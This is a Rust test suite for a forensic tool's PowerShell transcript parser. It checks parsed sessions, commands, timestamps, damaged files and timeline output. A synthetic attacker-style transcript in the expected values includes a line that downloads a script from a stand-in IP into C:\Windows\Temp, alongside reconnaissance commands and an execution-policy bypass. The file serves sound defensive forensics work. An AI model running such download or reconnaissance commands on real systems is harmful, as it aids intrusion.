// Copyright (C) 2026 Shirofune Security Co., Ltd.
//
// Unless explicitly acquired and licensed from Licensor under another license, the contents of this
// file are subject to the Reciprocal Public License ("RPL") Version 1.5, or subsequent versions as
// allowed by the RPL, and You may not copy or use this file in either source code or executable
// form, except in compliance with the terms and conditions of the RPL.
//
// All software distributed under the RPL is provided strictly on an "AS IS" basis, WITHOUT WARRANTY
// OF ANY KIND, EITHER EXPRESS OR IMPLIED, AND LICENSOR HEREBY DISCLAIMS ALL SUCH WARRANTIES,
// INCLUDING WITHOUT LIMITATION, ANY WARRANTIES OF MERCHANTABILITY, FITNESS FOR A PARTICULAR
// PURPOSE, QUIET ENJOYMENT, OR NON-INFRINGEMENT. See the RPL for specific language governing rights
// and limitations under the RPL.

//! `parse-file powershell-transcript` and its `auto-parse` and `super-timeline` integration, on
//! the public files in `test_files/powershell_transcript/`: plaso's two samples checked against
//! plaso's own expected values, transcripts PowerShell 7 wrote, and files written for these tests.

use serde_json::Value;
use sha2::{Digest, Sha256};
use std::collections::{BTreeMap, HashMap};
use std::path::{Path, PathBuf};
use std::process::Command;

const FIXTURES: &str = "test_files/powershell_transcript";
const ENGLISH: &str = "plaso/PowerShell_transcript.MSEDGEWIN10.pl4s0En1.20220721023749.txt";
const GERMAN: &str = "plaso/PowerShell_transcript.MySystem.rvARGulQ.20220824122111.txt";
const ALICE: &str = "synthetic/C/Users/alice/Documents/20240305/PowerShell_transcript.WS01.Kq7Lm2Xa.20240305091244.txt";
const POLICY: &str =
    "synthetic/C/Transcripts/20240306/PowerShell_transcript.SRV01.Zx9Pq4Rt.20240306220001.txt";

struct Run {
    code: i32,
    stdout: String,
    stderr: String,
}

impl Run {
    fn all(&self) -> String {
        format!("{}{}", self.stdout, self.stderr)
    }
}

fn run(args: &[&str]) -> Run {
    let out = Command::new(env!("CARGO_BIN_EXE_juntei"))
        .current_dir(env!("CARGO_MANIFEST_DIR"))
        .args(args)
        .output()
        .expect("juntei runs");
    Run {
        code: out.status.code().unwrap_or(-1),
        stdout: String::from_utf8_lossy(&out.stdout).to_string(),
        stderr: String::from_utf8_lossy(&out.stderr).to_string(),
    }
}

fn transcripts(args: &[&str]) -> Run {
    let mut all = vec!["parse-file", "powershell-transcript"];
    all.extend(args);
    all.extend(["-K", "-q"]);
    run(&all)
}

/// The records of `-t jsonl` on stdout.
fn rows(args: &[&str]) -> Vec<Value> {
    let mut all = args.to_vec();
    all.extend(["-t", "jsonl"]);
    let r = transcripts(&all);
    assert_eq!(r.code, 0, "{}", r.all());
    r.stdout
        .lines()
        .map(|line| serde_json::from_str(line).unwrap())
        .collect()
}

fn file_rows(path: &str) -> Vec<Value> {
    rows(&["-f", fixture(path).to_str().unwrap()])
}

fn csv_rows(path: &Path) -> (Vec<String>, Vec<HashMap<String, String>>) {
    let mut reader = csv::Reader::from_path(path).unwrap();
    let header: Vec<String> = reader.headers().unwrap().iter().map(String::from).collect();
    let rows = reader
        .records()
        .map(|r| {
            header
                .iter()
                .cloned()
                .zip(r.unwrap().iter().map(String::from))
                .collect()
        })
        .collect();
    (header, rows)
}

fn text<'a>(row: &'a Value, field: &str) -> &'a str {
    row[field].as_str().unwrap_or_default()
}

fn fixture(path: &str) -> PathBuf {
    Path::new(env!("CARGO_MANIFEST_DIR"))
        .join(FIXTURES)
        .join(path)
}

/// Every file under `dir` with its SHA-256.
fn hashes(dir: &Path) -> BTreeMap<PathBuf, String> {
    let mut out = BTreeMap::new();
    let mut pending = vec![dir.to_path_buf()];
    while let Some(dir) = pending.pop() {
        for entry in std::fs::read_dir(dir).unwrap().flatten() {
            let path = entry.path();
            if path.is_dir() {
                pending.push(path);
            } else {
                let digest = Sha256::digest(std::fs::read(&path).unwrap());
                out.insert(path, digest.iter().map(|b| format!("{b:02x}")).collect());
            }
        }
    }
    out
}

/// A record's lines as plaso joins them: the prompt and command, then the output, each line
/// without its surrounding spaces, blank lines left out.
fn plaso_lines(row: &Value) -> Vec<String> {
    let mut lines: Vec<String> = Vec::new();
    for (i, line) in text(row, "Command").lines().enumerate() {
        lines.push(if i == 0 && !text(row, "Prompt").is_empty() {
            format!("{} {line}", text(row, "Prompt"))
        } else {
            line.to_owned()
        });
    }
    lines.extend(text(row, "Output").lines().map(str::to_owned));
    lines
        .iter()
        .map(|line| line.trim().to_owned())
        .filter(|line| !line.is_empty())
        .collect()
}

#[test]
fn plaso_samples_give_plasos_values() {
    // plaso's tests/parsers/text_plugins/powershell_transcript.py, at the commit README.md names.
    let header = |row: &Value, user: &str, machine: &str, pid: &str, version: &str| {
        assert_eq!(row["User"], user);
        assert_eq!(row["RunAsUser"], user);
        assert_eq!(
            format!(
                "{} ({})",
                text(row, "Machine"),
                text(row, "OperatingSystem")
            ),
            machine
        );
        assert_eq!(
            row["HostApplication"],
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
        );
        assert_eq!(row["ProcessID"], pid);
        assert_eq!(row["PowerShellVersion"], version);
        assert_eq!(row["PowerShellEdition"], "Desktop");
        assert_eq!(row["Details"]["CLRVersion"], "4.0.30319.42000");
        assert_eq!(row["Details"]["WSManStackVersion"], "3.0");
        assert_eq!(row["Details"]["PSRemotingProtocolVersion"], "2.3");
        assert_eq!(row["Details"]["SerializationVersion"], "1.1.0.1");
    };

    let english = file_rows(ENGLISH);
    let kinds: Vec<&str> = english.iter().map(|r| text(r, "EntryType")).collect();
    assert_eq!(kinds, ["TranscriptStart", "Command", "TranscriptEnd"]);
    let start = &english[0];
    header(
        start,
        r"MSEDGEWIN10\IEUser",
        "MSEDGEWIN10 (Microsoft Windows NT 10.0.17763.0)",
        "6456",
        "5.1.17763.1852",
    );
    assert_eq!(start["Time"], "2022-07-21 02:37:49");
    assert_eq!(start["TimeZone"], "Local");
    assert_eq!(start["Details"]["BuildVersion"], "10.0.17763.1852");
    assert_eq!(
        start["Details"]["PSCompatibleVersions"],
        "1.0, 2.0, 3.0, 4.0, 5.0, 5.1.17763.1852"
    );
    assert_eq!(
        plaso_lines(&english[1]).join("; "),
        r"PS C:\Windows\system32> whoami; msedgewin10\ieuser"
    );
    assert_eq!(english[1]["Location"], r"C:\Windows\system32");
    assert_eq!(english[2]["Time"], "2022-07-21 02:37:59");
    assert!(
        english
            .iter()
            .all(|r| r["Problems"] == serde_json::json!([]))
    );

    // plaso reads the German file's first two parts: the session up to its first command start
    // time, then the command at 12:31:14. Its third command is after both.
    let german = file_rows(GERMAN);
    let start = &german[0];
    header(
        start,
        r"DE\User",
        "MySystem (Microsoft Windows NT 10.0.19044.0)",
        "18716",
        "5.1.19041.1682",
    );
    assert_eq!(start["Time"], "2022-08-24 12:21:11");
    assert_eq!(
        start["Details"]["Title"],
        "nStart der Windows PowerShell-Aufzeichnung"
    );
    let first: Vec<String> = german[..6].iter().flat_map(plaso_lines).collect();
    assert_eq!(
        first.join("; "),
        "Die Aufzeichnung wurde gestartet. Die Ausgabedatei ist \"C:\\Users\\User\\Documents\\PowerShell_transcript.MySystem.rvARGulQ.20220824122111.txt\".; \
         PS C:\\Users\\User> whoami; de\\User; PS C:\\Users\\User> echo $null >> filename; \
         PS C:\\Users\\User> ping 8.8.8.8; Ping wird ausgeführt für 8.8.8.8 mit 32 Bytes Daten:; \
         Zeitüberschreitung der Anforderung.; Ping-Statistik für 8.8.8.8:; \
         Pakete: Gesendet = 1, Empfangen = 0, Verloren = 1; (100% Verlust),; STRG-C; \
         PS C:\\Users\\User> TerminatingError(): \"Die Pipeline wurde beendet.\"; \
         >> TerminatingError(): \"Die Pipeline wurde beendet.\"; \
         PS C:\\Users\\User> Get-Content .\\myfile.txt; VERBOSE: Simple Test"
    );
    assert!(german[1..6].iter().all(|r| r["Time"].is_null()));
    let timed = &german[6];
    assert_eq!(timed["Time"], "2022-08-24 12:31:14");
    assert_eq!(
        plaso_lines(timed).join("; "),
        "PS C:\\Users\\User\\Documents> ping 127.0.0.1 -n 5; \
         Ping wird ausgeführt für 127.0.0.1 mit 32 Bytes Daten:; \
         Antwort von 127.0.0.1: Bytes=32 Zeit<1ms TTL=128; \
         Antwort von 127.0.0.1: Bytes=32 Zeit<1ms TTL=128; \
         Antwort von 127.0.0.1: Bytes=32 Zeit<1ms TTL=128; \
         Antwort von 127.0.0.1: Bytes=32 Zeit=1ms TTL=128; \
         Antwort von 127.0.0.1: Bytes=32 Zeit<1ms TTL=128; \
         Ping-Statistik für 127.0.0.1:; Pakete: Gesendet = 5, Empfangen = 5, Verloren = 0; \
         (0% Verlust),; Ca. Zeitangaben in Millisek.:; Minimum = 0ms, Maximum = 1ms, Mittelwert = 0ms"
    );
    assert_eq!(german[7]["Time"], "2022-08-24 12:42:37");
    assert_eq!(german[7]["Command"], r"rm .\filename");
    assert_eq!(german[7]["LastLine"], 56);
    assert_eq!(german.len(), 8, "the session has no end");
}

#[test]
fn powershell_7_transcripts() {
    // Interactive, with invocation headers: a command on three lines, an error, then the end.
    let rows = rows(&["-d", fixture("pwsh7").to_str().unwrap()]);
    let file = |id: &str| -> Vec<&Value> {
        rows.iter()
            .filter(|r| text(r, "SourceFile").contains(id))
            .collect()
    };
    let interactive = file("Rk3vQz8L");
    let commands: Vec<&str> = interactive
        .iter()
        .filter(|r| r["EntryType"] == "Command")
        .map(|r| text(r, "Command"))
        .collect();
    assert_eq!(
        commands,
        [
            "whoami",
            "foreach ($i in 1..2) {\n\"item $i\"\n}",
            "Get-Item nope",
            "Stop-Transcript"
        ]
    );
    let foreach = interactive[2];
    assert_eq!(foreach["Time"], "2026-12-23 07:04:05");
    assert_eq!(foreach["Output"], "item 1\nitem 2");
    assert_eq!(foreach["Location"], "/home/analyst/work");
    assert_eq!(
        (foreach["FirstLine"].clone(), foreach["LastLine"].clone()),
        (26.into(), 33.into())
    );
    assert_eq!(interactive[0]["PowerShellEdition"], "Core");
    assert_eq!(interactive[0]["Details"]["Platform"], "Unix");
    assert_eq!(interactive[0]["Details"]["GitCommitId"], "7.6.6");
    assert_eq!(
        interactive[0]["Output"],
        "Transcript started, output file is ./interactive.txt"
    );

    // A scripted run records no command lines: its output belongs to the session, and the
    // host application holds the whole script.
    let scripted = file("Hq4mT9sa");
    assert_eq!(scripted.len(), 2);
    let host = text(scripted[0], "HostApplication");
    assert!(
        host.starts_with("/opt/microsoft/powershell/7/pwsh.dll -NoProfile -NonInteractive -Command \nStart-Transcript -Path ./scripted.txt | Out-Null\n"),
        "{host}"
    );
    assert!(host.ends_with("Stop-Transcript | Out-Null"), "{host}");
    assert_eq!(scripted[0]["ProcessID"], "2006193");
    assert!(text(scripted[0], "Output").contains("Write-Error: boom"));

    // A minimal header, then a full one appended to the same file.
    let minimal = file("zP8kD3rw");
    let kinds: Vec<(&str, i64)> = minimal
        .iter()
        .map(|r| (text(r, "EntryType"), r["Session"].as_i64().unwrap()))
        .collect();
    assert_eq!(
        kinds,
        [
            ("TranscriptStart", 1),
            ("TranscriptEnd", 1),
            ("TranscriptStart", 2),
            ("TranscriptEnd", 2)
        ]
    );
    assert!(minimal[0]["User"].is_null());
    assert_eq!(minimal[0]["Output"], "min");
    assert_eq!(minimal[2]["User"], r"host01\analyst");
    assert_eq!(minimal[2]["Output"], "appended");

    // Without PSReadLine and stopped by killing the process: no end.
    let killed = file("b7NwX2pd");
    assert_eq!(killed.len(), 2);
    assert_eq!(killed[1]["Command"], "whoami");
    assert!(killed[1]["Time"].is_null());

    // Policy transcription writes the header again in the same process: two sessions, both
    // under the same process ID, `PS>` prompts and `>>` lines.
    let policy = file("Tfl2tYuH");
    let starts: Vec<&&Value> = policy
        .iter()
        .filter(|r| r["EntryType"] == "TranscriptStart")
        .collect();
    assert_eq!(starts.len(), 2);
    assert!(starts.iter().all(|r| r["ProcessID"] == "2027584"));
    let invocation = policy
        .iter()
        .find(|r| text(r, "Command").starts_with("CommandInvocation(Out-String)"))
        .unwrap();
    assert_eq!(invocation["Prompt"], "PS>");
    assert_eq!(
        text(invocation, "Command").lines().nth(1).unwrap(),
        ">> ParameterBinding(Out-String): name=\"InputObject\"; value=\"Cannot find path '/nonexistent' because it does not exist.\""
    );

    let r = transcripts(&["-d", fixture("pwsh7").to_str().unwrap()]);
    assert!(r.stdout.contains("Sessions: 9"), "{}", r.stdout);
    assert!(
        r.stdout.contains("Sessions without a transcript end: 1"),
        "{}",
        r.stdout
    );
}

#[test]
fn windows_powershell_sessions_and_damaged_files() {
    let alice = file_rows(ALICE);
    let commands: Vec<(&str, &str, &str)> = alice
        .iter()
        .filter(|r| r["EntryType"] == "Command")
        .map(|r| {
            (
                text(r, "RemoteComputer"),
                text(r, "Prompt"),
                text(r, "Command"),
            )
        })
        .collect();
    assert_eq!(
        commands,
        [
            ("", r"PS C:\Users\alice>", r"cd C:\Windows\Temp"),
            (
                "",
                r"PS C:\Windows\Temp>",
                "Invoke-WebRequest -Uri http://203.0.113.7/a.ps1 -OutFile a.ps1"
            ),
            ("", r"PS C:\Windows\Temp>", "$s = @\"\nfirst line\n\"@"),
            (
                "",
                r"PS C:\Windows\Temp>",
                "Get-ChildItem | ForEach-Object {\n    $_.Name\n}"
            ),
            (
                "",
                r"PS C:\Windows\Temp>",
                "Get-Process -Id $PID |\nSelect-Object -ExpandProperty Name"
            ),
            (
                "",
                r"PS C:\Windows\Temp>",
                "Enter-PSSession -ComputerName SRV01"
            ),
            (
                "SRV01",
                r"[SRV01]: PS C:\Users\alice\Documents>",
                "hostname"
            ),
            ("SRV01", r"[SRV01]: PS C:\Users\alice\Documents>", "exit"),
            ("", r"PS C:\Windows\Temp>", "$Host.EnterNestedPrompt()"),
            ("", r"PS C:\Windows\Temp>>", "$error.Count"),
            ("", r"PS C:\Windows\Temp>>", "exit"),
            ("", r"PS C:\Windows\Temp>", r"Get-Item .\missing.txt"),
            ("", r"PS C:\Windows\Temp>", "Stop-Transcript"),
            ("", r"PS C:\Users\alice>", "whoami /priv"),
            ("", r"PS C:\Users\alice>", "Get-Date"),
        ]
    );
    let error = alice
        .iter()
        .find(|r| r["Command"] == r"Get-Item .\missing.txt")
        .unwrap();
    assert!(text(error, "Output").ends_with(
        "    + FullyQualifiedErrorId : PathNotFound,Microsoft.PowerShell.Commands.GetItemCommand"
    ));
    assert_eq!(error["LastLine"], 46);
    // The appended session's invocation headers, one with a date that does not exist.
    let priv_ = alice
        .iter()
        .find(|r| r["Command"] == "whoami /priv")
        .unwrap();
    assert_eq!(priv_["Time"], "2024-03-05 10:15:03");
    assert_eq!(priv_["Session"], 2);
    assert_eq!(priv_["SessionStart"], "2024-03-05 10:15:00");
    assert_eq!(priv_["ProcessID"], "7388");
    assert_eq!(
        priv_["Output"],
        "PRIVILEGES INFORMATION\n----------------------"
    );
    let date = alice.iter().find(|r| r["Command"] == "Get-Date").unwrap();
    assert!(date["Time"].is_null());
    assert_eq!(date["Problems"][0], "Not a valid time: 20240230101510");

    // UTF-16LE, a host application on three lines, `PS>` and a command on three lines.
    let policy = file_rows(POLICY);
    assert_eq!(policy[0]["User"], r"CORP\SRV01$");
    assert_eq!(policy[0]["RunAsUser"], r"NT AUTHORITY\SYSTEM");
    assert_eq!(
        policy[0]["HostApplication"],
        "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -NoProfile -ExecutionPolicy Bypass -Command \"& {\nGet-Service -Name Spooler | Stop-Service\n}\""
    );
    assert_eq!(policy[0]["ProcessID"], "4120");
    assert_eq!(
        policy[1]["Command"],
        "& {\nGet-Service -Name Spooler | Stop-Service\n}"
    );
    assert_eq!(policy[1]["Time"], "2024-03-06 22:00:02");
    assert!(
        policy
            .iter()
            .all(|r| r["Problems"] == serde_json::json!([]))
    );

    // The short header of Windows PowerShell 2.0 to 4.0.
    let old = file_rows("synthetic/C/Users/bob/Documents/PowerShell_transcript.20131002142734.txt");
    assert_eq!(old[0]["User"], r"WS02\bob");
    assert_eq!(old[0]["Machine"], "WS02");
    assert_eq!(
        old[0]["OperatingSystem"],
        "Microsoft Windows NT 6.1.7601 Service Pack 1"
    );
    assert!(old[0]["ProcessID"].is_null());
    assert_eq!(old[1]["Command"], "net user");
    assert_eq!(old[3]["Time"], "2013-10-02 14:28:00");

    // Without its start, and cut in its header.
    let carved =
        file_rows("synthetic/carved/PowerShell_transcript.WS01.Tr8Hd1Qw.20240305113000.txt");
    let kinds: Vec<&str> = carved.iter().map(|r| text(r, "EntryType")).collect();
    assert_eq!(kinds, ["Output", "Command", "TranscriptEnd"]);
    for row in &carved {
        assert!(row["Session"].is_null());
        assert_eq!(
            row["Problems"],
            serde_json::json!(["Before any transcript start in the file: its start is missing"])
        );
    }
    let cut = file_rows("synthetic/carved/PowerShell_transcript.WS01.Pw5Ns7Ke.20240305130000.txt");
    assert_eq!(cut.len(), 1);
    assert_eq!(cut[0]["User"], r"CORP\alice");
    assert_eq!(
        cut[0]["HostApplication"],
        r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
    );
    assert_eq!(
        cut[0]["Problems"][0],
        "The header has no closing line of asterisks: the file is cut short"
    );
}

#[test]
fn csv_and_json_hold_the_same_values() {
    let dir = tempfile::tempdir().unwrap();
    let out = dir.path().join("transcripts.csv");
    let r = transcripts(&["-d", FIXTURES, "-o", out.to_str().unwrap()]);
    assert_eq!(r.code, 0, "{}", r.all());
    for needle in [
        "PowerShell transcripts: 14",
        "Transcripts parsed: 14",
        "Sessions: 16",
        "Sessions without a transcript end: 4",
        "Records: 67 (Command: 38, Output: 1, TranscriptEnd: 12, TranscriptStart: 16)",
        "Commands with a start time: 14 of 38",
        "Records with problems (see Problems): 5",
        r"CORP\alice (3 sessions)",
    ] {
        assert!(r.stdout.contains(needle), "{needle}: {}", r.stdout);
    }
    let (header, csv) = csv_rows(&out);
    assert_eq!(
        header,
        [
            "Time",
            "TimeZone",
            "EntryType",
            "Session",
            "SessionStart",
            "Prompt",
            "Location",
            "RemoteComputer",
            "Command",
            "Output",
            "User",
            "RunAsUser",
            "ConfigurationName",
            "Machine",
            "OperatingSystem",
            "HostApplication",
            "ProcessID",
            "PowerShellVersion",
            "PowerShellEdition",
            "Details",
            "SourceFile",
            "FirstLine",
            "LastLine",
            "Problems",
        ]
    );
    let json = rows(&["-d", FIXTURES]);
    assert_eq!(csv.len(), json.len());
    assert_eq!(csv.len(), 67);
    for (row, record) in csv.iter().zip(&json) {
        for column in &header {
            match column.as_str() {
                "Session" | "FirstLine" | "LastLine" => {
                    let want = if record[column].is_null() {
                        String::new()
                    } else {
                        record[column].to_string()
                    };
                    assert_eq!(row[column], want, "{column}");
                }
                "Problems" => {
                    let problems: Vec<&str> = record["Problems"]
                        .as_array()
                        .unwrap()
                        .iter()
                        .map(|p| p.as_str().unwrap())
                        .collect();
                    assert_eq!(row["Problems"], problems.join("; "));
                }
                "Details" => {
                    let details: Vec<String> = record["Details"]
                        .as_object()
                        .unwrap()
                        .iter()
                        .map(|(k, v)| format!("{k}: {}", v.as_str().unwrap()))
                        .collect();
                    let mut got: Vec<&str> = if row["Details"].is_empty() {
                        Vec::new()
                    } else {
                        row["Details"].split("; ").collect()
                    };
                    let mut want: Vec<&str> = details.iter().map(String::as_str).collect();
                    got.sort_unstable();
                    want.sort_unstable();
                    assert_eq!(got, want);
                }
                _ => assert_eq!(row[column], text(record, column), "{column}"),
            }
        }
        assert!(!row["SourceFile"].contains('\\') && !Path::new(&row["SourceFile"]).is_absolute());
    }
}

#[test]
fn other_files_are_refused_and_leave_output_alone() {
    let dir = tempfile::tempdir().unwrap();
    let other = dir.path().join("notes.txt");
    std::fs::write(&other, "PS C:\\> whoami\r\nnot a transcript\r\n").unwrap();
    let r = transcripts(&["-f", other.to_str().unwrap()]);
    assert_eq!(r.code, 1);
    assert!(
        r.all()
            .contains("no PowerShell transcript header, footer or command start time"),
        "{}",
        r.all()
    );
    let r = transcripts(&["-d", dir.path().to_str().unwrap()]);
    assert_eq!(r.code, 1);
    assert!(r.all().contains("No PowerShell transcripts"), "{}", r.all());
    let empty = dir
        .path()
        .join("PowerShell_transcript.WS01.AbCdEf12.20240305000000.txt");
    std::fs::write(&empty, []).unwrap();
    let saved = dir.path().join("report.csv");
    std::fs::write(&saved, b"existing report").unwrap();
    let r = transcripts(&[
        "-d",
        dir.path().to_str().unwrap(),
        "-o",
        saved.to_str().unwrap(),
        "-C",
    ]);
    assert_eq!(r.code, 1);
    assert!(r.all().contains("empty"), "{}", r.all());
    assert!(
        r.all()
            .contains("No supported PowerShell transcript records were found"),
        "{}",
        r.all()
    );
    assert_eq!(std::fs::read(&saved).unwrap(), b"existing report");
}

#[test]
fn help_names_the_command_and_its_options() {
    let r = run(&["parse-file", "powershell-transcript", "-h"]);
    assert_eq!(r.code, 0, "{}", r.all());
    for needle in [
        "juntei parse-file powershell-transcript <INPUT> [OPTIONS]",
        "PowerShell_transcript.<computer>.<id>.<time>.txt",
        "--directory <DIR>",
        "--file <FILE>",
        "--output <FILE>",
        "--output-type <TYPE>",
        "--clobber",
    ] {
        assert!(r.stdout.contains(needle), "{needle}: {}", r.stdout);
    }
    let r = run(&["parse-file", "-h"]);
    assert!(r.stdout.contains("powershell-transcript"), "{}", r.stdout);
}

#[test]
fn auto_parse_saves_the_transcripts_under_shell_history_and_the_timelines() {
    let dir = tempfile::tempdir().unwrap();
    let evidence = dir.path().join("evidence");
    let documents = evidence.join("HOST1/C/Users/alice/Documents/20240305");
    let policy = evidence.join("HOST1/C/Transcripts/20240306");
    for folder in [&documents, &policy] {
        std::fs::create_dir_all(folder).unwrap();
    }
    for (from, to) in [(ALICE, &documents), (POLICY, &policy)] {
        let name = Path::new(from).file_name().unwrap();
        std::fs::copy(fixture(from), to.join(name)).unwrap();
    }
    let empty = evidence.join("HOST2/C/Users/bob/Documents");
    std::fs::create_dir_all(&empty).unwrap();
    for host in ["HOST1", "HOST2"] {
        std::fs::create_dir_all(evidence.join(host).join("C/Windows/System32")).unwrap();
    }
    std::fs::write(
        empty.join("PowerShell_transcript.WS02.Ab12Cd34.20240101000000.txt"),
        [],
    )
    .unwrap();
    let before = hashes(&evidence);
    let output = dir.path().join("parsed");
    let timeline = dir.path().join("timeline.jsonl");
    let r = run(&[
        "auto-parse",
        "-d",
        evidence.to_str().unwrap(),
        "-o",
        output.to_str().unwrap(),
        "-j",
        timeline.to_str().unwrap(),
        "-Z",
        "+09:00",
        "-K",
        "-q",
    ]);
    assert_eq!(r.code, 0, "{}", r.all());
    assert_eq!(hashes(&evidence), before);

    let (header, rows) = csv_rows(&output.join("HOST1/ShellHistory/PowerShellTranscripts.csv"));
    assert_eq!(header[0], "Time");
    assert_eq!(rows.len(), 18 + 4);
    assert!(rows.iter().all(
        |row| row["SourceFile"].starts_with("Users/alice/Documents/20240305/")
            || row["SourceFile"].starts_with("Transcripts/20240306/")
    ),);
    // Local times stay as written.
    let priv_ = rows
        .iter()
        .find(|row| row["Command"] == "whoami /priv")
        .unwrap();
    assert_eq!(priv_["Time"], "2024-03-05 10:15:03");
    assert_eq!(priv_["TimeZone"], "Local");
    assert!(
        !output
            .join("HOST2/ShellHistory/PowerShellTranscripts.csv")
            .exists()
    );

    let manifest: Value =
        serde_json::from_str(&std::fs::read_to_string(output.join("manifest.json")).unwrap())
            .unwrap();
    let tasks: Vec<&Value> = manifest["Tasks"]
        .as_array()
        .unwrap()
        .iter()
        .filter(|task| task["Artifact"] == "powershell-transcript" && task["Purpose"] == "artifact")
        .collect();
    assert_eq!(tasks.len(), 2);
    for task in &tasks {
        assert_eq!(task["Category"], "ShellHistory");
        let command: Vec<&str> = task["Command"]
            .as_array()
            .unwrap()
            .iter()
            .map(|arg| arg.as_str().unwrap())
            .collect();
        assert_eq!(command[1..4], ["parse-file", "powershell-transcript", "-d"]);
        if task["Comp"] == "HOST2" {
            assert_eq!(task["Status"], "skipped", "{task}");
        } else {
            assert_eq!(task["Status"], "succeeded", "{task}");
        }
    }

    for path in hashes(&output).into_keys() {
        let content = String::from_utf8_lossy(&std::fs::read(&path).unwrap()).into_owned();
        let root = dir.path().to_string_lossy().into_owned();
        assert!(!content.contains(&root), "{} names {root}", path.display());
    }

    // super-timeline: the starts, ends and timed commands, once an offset is assumed.
    let mut events = Vec::new();
    for extra in [None, Some(["--assume-offset", "+09:00"])] {
        let out = dir.path().join("super.jsonl");
        let mut args = vec![
            "super-timeline",
            "--no-compression",
            "-d",
            output.to_str().unwrap(),
            "--artifact",
            "powershell-transcript",
            "-o",
            out.to_str().unwrap(),
            "-t",
            "jsonl",
            "-C",
            "-K",
            "-q",
        ];
        if let Some(extra) = extra {
            args.extend(extra);
        }
        let r = run(&args);
        assert_eq!(r.code, 0, "{}", r.all());
        let list: Vec<Value> = std::fs::read_to_string(&out)
            .unwrap()
            .lines()
            .map(|line| serde_json::from_str(line).unwrap())
            .collect();
        events.push(list);
    }
    assert!(events[0].is_empty(), "{:?}", events[0]);
    let mut types: BTreeMap<String, usize> = BTreeMap::new();
    for event in &events[1] {
        assert_eq!(event["Artifact"], "powershell-transcript");
        assert_eq!(event["Comp"], "HOST1");
        *types
            .entry(text(event, "TimestampType").to_owned())
            .or_default() += 1;
    }
    assert_eq!(types["PowerShell transcript start"], 3);
    assert_eq!(types["PowerShell transcript end"], 2);
    assert_eq!(types["PowerShell command (transcript)"], 3);
    let timed = rows.iter().filter(|row| !row["Time"].is_empty()).count();
    assert_eq!(events[1].len(), timed);
    let command = events[1]
        .iter()
        .find(|e| e["Path"] == "whoami /priv")
        .unwrap();
    assert_eq!(text(command, "Timestamp"), "2024-03-05T01:15:03.000000000Z");
    assert_eq!(command["User"], r"CORP\alice");
}

#[test]
fn an_invocation_header_does_not_prove_a_command_was_recorded() {
    let dir = tempfile::tempdir().unwrap();
    let evidence = dir.path().join("evidence");
    let drive = evidence.join("HOST/C");
    std::fs::create_dir_all(drive.join("Windows/System32")).unwrap();
    let transcript = drive.join("PowerShell_transcript.TEST.txt");
    let sep = "**********************";
    let marker = format!("{sep}\nCommand start time: 20240305101503\n{sep}\n");
    std::fs::write(
        &transcript,
        format!("{sep}\nPowerShell transcript start\nStart time: 20240305101500\n{sep}\n{marker}{marker}\n{marker}PS C:\\> \n{marker}PS> Get-Date\n"),
    ).unwrap();
    let parsed = dir.path().join("parsed");
    let input = transcript.to_str().unwrap();
    let records = rows(&["-f", input]);
    assert_eq!(records.len(), 5);
    for row in &records[1..4] {
        assert_eq!(row["EntryType"], "InvocationHeader");
        assert!(row["Command"].is_null());
        assert_eq!(
            row["Problems"][0],
            "No command after this command start time"
        );
    }
    let csv = dir.path().join("PowerShellTranscripts.csv");
    let summary = transcripts(&["-f", input, "-o", csv.to_str().unwrap()]);
    assert_eq!(summary.code, 0, "{}", summary.all());
    assert!(
        summary.all().contains("Commands with a start time: 1 of 1"),
        "{}",
        summary.all()
    );

    let r = run(&[
        "auto-parse",
        "-d",
        evidence.to_str().unwrap(),
        "-o",
        parsed.to_str().unwrap(),
        "-K",
        "-q",
    ]);
    assert_eq!(r.code, 0, "{}", r.all());
    let out = dir.path().join("events.jsonl");
    let r = run(&[
        "super-timeline",
        "--no-compression",
        "-d",
        parsed.to_str().unwrap(),
        "--artifact",
        "powershell-transcript",
        "--assume-offset",
        "+00:00",
        "-o",
        out.to_str().unwrap(),
        "-t",
        "jsonl",
        "-K",
        "-q",
    ]);
    assert_eq!(r.code, 0, "{}", r.all());
    let events: Vec<Value> = std::fs::read_to_string(out)
        .unwrap()
        .lines()
        .map(|line| serde_json::from_str(line).unwrap())
        .collect();
    assert_eq!(events.len(), 5);
    let mut missing = 0;
    let mut commands = 0;
    for event in events {
        match text(&event, "TimestampType") {
            "PowerShell invocation header (command missing)" => {
                assert_eq!(event["Details"]["TimeRole"], "observation");
                assert_eq!(event["Path"], "");
                missing += 1;
            }
            "PowerShell command (transcript)" => {
                assert_eq!(event["Path"], "Get-Date");
                assert_eq!(event["Details"]["TimeRole"], "execution");
                commands += 1;
            }
            "PowerShell transcript start" => {}
            _ => panic!("Unexpected event {event}"),
        }
    }
    assert_eq!((missing, commands), (3, 1));
}
